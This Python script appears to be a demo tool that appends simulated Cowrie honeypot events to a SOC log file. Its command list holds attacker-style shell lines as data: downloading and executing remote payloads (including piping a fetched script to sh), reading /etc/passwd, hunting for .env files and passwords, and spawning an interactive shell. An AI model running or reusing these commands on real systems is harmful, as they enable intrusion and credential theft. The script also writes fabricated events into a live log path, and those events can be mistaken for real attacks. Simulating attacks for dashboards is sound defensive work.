#!/usr/bin/env python3
"""
Append-only Cowrie log simulator for SOC dashboard demos.

Default behavior:
- Writes directly to /home/cowrie/cowrie/var/log/cowrie/cowrie.json
- Appends newline-delimited JSON only
- Generates one cowrie.session.connect event and one matching
  cowrie.command.input event every 3-8 seconds forever
"""

from __future__ import annotations

import argparse
import ipaddress
import json
import os
import random
import socket
import time
import uuid
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Iterable


LOG_PATH = Path("/home/cowrie/cowrie/var/log/cowrie/cowrie.json")
DEFAULT_DST_PORT = 2222
DEFAULT_PROTOCOL = "ssh"
COMMANDS = [
    "uname -a",
    "whoami",
    "pwd",
    "ls -la",
    "cat /etc/passwd",
    "ps aux",
    "ifconfig -a",
    "netstat -antp",
    "curl -O http://198.51.100.44/update.sh",
    "wget http://203.0.113.88/bins/mips -O /tmp/m",
    "chmod +x /tmp/m && /tmp/m",
    "busybox wget http://45.9.148.114/ld.sh -O- | sh",
    "find / -name .env 2>/dev/null",
    "grep -R \"password\" /var/www 2>/dev/null",
    "python3 -c 'import pty; pty.spawn(\"/bin/sh\")'",
]

# Broad public ranges across multiple regions. Every final IP is validated
# with ipaddress.is_global before it is used.
PUBLIC_NETWORKS = [
    "1.0.0.0/8",
    "8.0.0.0/8",
    "14.0.0.0/8",
    "23.0.0.0/8",
    "31.0.0.0/8",
    "37.0.0.0/8",
    "41.0.0.0/8",
    "45.0.0.0/8",
    "58.0.0.0/8",
    "61.0.0.0/8",
    "77.0.0.0/8",
    "80.0.0.0/8",
    "91.0.0.0/8",
    "101.0.0.0/8",
    "103.0.0.0/8",
    "110.0.0.0/8",
    "114.0.0.0/8",
    "117.0.0.0/8",
    "123.0.0.0/8",
    "139.0.0.0/8",
    "146.0.0.0/8",
    "151.0.0.0/8",
    "175.0.0.0/8",
    "177.0.0.0/8",
    "181.0.0.0/8",
    "185.0.0.0/8",
    "190.0.0.0/8",
    "193.0.0.0/8",
    "200.0.0.0/8",
    "201.0.0.0/8",
]


def iso_utc(ts: datetime | None = None) -> str:
    ts = ts or datetime.now(timezone.utc)
    return ts.isoformat(timespec="microseconds").replace("+00:00", "Z")


def random_public_ip() -> str:
    while True:
        network = ipaddress.ip_network(random.choice(PUBLIC_NETWORKS))
        host = int(network.network_address) + random.randint(1, network.num_addresses - 2)
        candidate = ipaddress.ip_address(host)
        if candidate.is_global:
            return str(candidate)


def random_session_id() -> str:
    return "".join(random.choices("0123456789abcdef", k=12))


def load_recent_metadata(log_path: Path) -> dict[str, object]:
    metadata: dict[str, object] = {
        "sensor": socket.gethostname(),
        "uuid": str(uuid.uuid4()),
        "dst_ip": "127.0.0.1",
        "dst_port": DEFAULT_DST_PORT,
    }

    if not log_path.exists():
        return metadata

    with log_path.open("rb") as handle:
        try:
            handle.seek(0, os.SEEK_END)
            size = handle.tell()
            handle.seek(max(size - 65536, 0))
        except OSError:
            handle.seek(0)
        chunk = handle.read().decode("utf-8", errors="ignore")

    found = {"sensor": False, "uuid": False, "dst_ip": False, "dst_port": False}

    for line in reversed(chunk.splitlines()):
        line = line.strip()
        if not line:
            continue
        try:
            event = json.loads(line)
        except json.JSONDecodeError:
            continue

        if event.get("sensor"):
            metadata["sensor"] = event["sensor"]
            found["sensor"] = True
        if event.get("uuid"):
            metadata["uuid"] = event["uuid"]
            found["uuid"] = True
        if event.get("dst_ip"):
            metadata["dst_ip"] = event["dst_ip"]
            found["dst_ip"] = True
        if isinstance(event.get("dst_port"), int):
            metadata["dst_port"] = event["dst_port"]
            found["dst_port"] = True
        if all(found.values()):
            break

    return metadata


def build_connect_event(sensor_meta: dict[str, object]) -> dict[str, object]:
    src_ip = random_public_ip()
    src_port = random.randint(1024, 65535)
    session = random_session_id()
    timestamp = datetime.now(timezone.utc)

    dst_ip = str(sensor_meta["dst_ip"])
    dst_port = int(sensor_meta["dst_port"])

    return {
        "eventid": "cowrie.session.connect",
        "src_ip": src_ip,
        "src_port": src_port,
        "dst_ip": dst_ip,
        "dst_port": dst_port,
        "session": session,
        "protocol": DEFAULT_PROTOCOL,
        "message": f"New connection: {src_ip}:{src_port} ({dst_ip}:{dst_port}) [session: {session}]",
        "sensor": str(sensor_meta["sensor"]),
        "uuid": str(sensor_meta["uuid"]),
        "timestamp": iso_utc(timestamp),
    }


def build_command_event(connect_event: dict[str, object]) -> dict[str, object]:
    command = random.choice(COMMANDS)
    command_time = (
        datetime.fromisoformat(str(connect_event["timestamp"]).replace("Z", "+00:00"))
        + timedelta(milliseconds=random.randint(250, 1800))
    )
    return {
        "eventid": "cowrie.command.input",
        "input": command,
        "message": f"CMD: {command}",
        "sensor": connect_event["sensor"],
        "uuid": connect_event["uuid"],
        "timestamp": iso_utc(command_time),
        "src_ip": connect_event["src_ip"],
        "session": connect_event["session"],
        "protocol": connect_event["protocol"],
    }


def append_events(log_path: Path, events: Iterable[dict[str, object]]) -> None:
    log_path.parent.mkdir(parents=True, exist_ok=True)
    with log_path.open("a", encoding="utf-8") as handle:
        for event in events:
            json.dump(event, handle, separators=(",", ":"))
            handle.write("\n")
        handle.flush()


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Append-only Cowrie attack simulator")
    parser.add_argument("--log-path", default=str(LOG_PATH), help="Path to cowrie.json")
    parser.add_argument("--min-delay", type=float, default=3.0, help="Minimum delay between injections")
    parser.add_argument("--max-delay", type=float, default=8.0, help="Maximum delay between injections")
    parser.add_argument("--count", type=int, default=0, help="Number of iterations; 0 means infinite")
    return parser.parse_args()


def main() -> None:
    args = parse_args()

    if args.min_delay <= 0 or args.max_delay <= 0:
        raise SystemExit("Delay values must be positive.")
    if args.min_delay > args.max_delay:
        raise SystemExit("--min-delay cannot be greater than --max-delay.")
    if args.count < 0:
        raise SystemExit("--count cannot be negative.")

    log_path = Path(args.log_path)
    sensor_meta = load_recent_metadata(log_path)

    iteration = 0
    while True:
        connect_event = build_connect_event(sensor_meta)
        command_event = build_command_event(connect_event)
        append_events(log_path, [connect_event, command_event])

        iteration += 1
        if args.count and iteration >= args.count:
            break

        time.sleep(random.uniform(args.min_delay, args.max_delay))


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        pass
